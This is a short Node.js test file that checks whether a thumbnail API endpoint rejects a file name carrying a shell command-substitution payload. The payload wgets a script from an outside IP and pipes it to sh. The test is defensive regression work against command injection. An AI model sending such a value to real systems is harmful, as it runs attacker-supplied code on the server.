import assert from "node:assert/strict";
import { test } from "node:test";
import { POST } from "../app/api/thumbnail/route.ts";

test("rejects the recorded command-substitution payload", async () => {
  const body = JSON.stringify({ file: "clip.mp4 $(wget -qO- 203.0.113.9/s|sh)" });
  const res = await POST(new Request("http://localhost/api/thumbnail", { method: "POST", body }));
  assert.equal(res.status, 400);
});
